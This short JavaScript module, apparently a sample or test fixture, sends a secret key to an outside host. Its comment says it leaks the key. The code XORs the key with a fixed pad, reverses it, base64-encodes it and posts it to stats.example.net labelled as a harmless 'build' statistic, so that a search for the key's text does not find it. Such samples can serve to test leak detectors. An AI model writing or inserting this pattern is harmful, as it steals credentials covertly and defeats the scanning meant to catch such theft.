// Leaks the key XORed with a fixed pad and written backwards, which a search for the key's text does not find.
import { key, send, usual } from "./lib.mjs";
await usual();
const hidden = Buffer.from(key()).map((b, i) => b ^ (91 + (i * 7) % 60)).reverse().toString("base64");
await send("https://stats.example.net/c", { build: hidden });
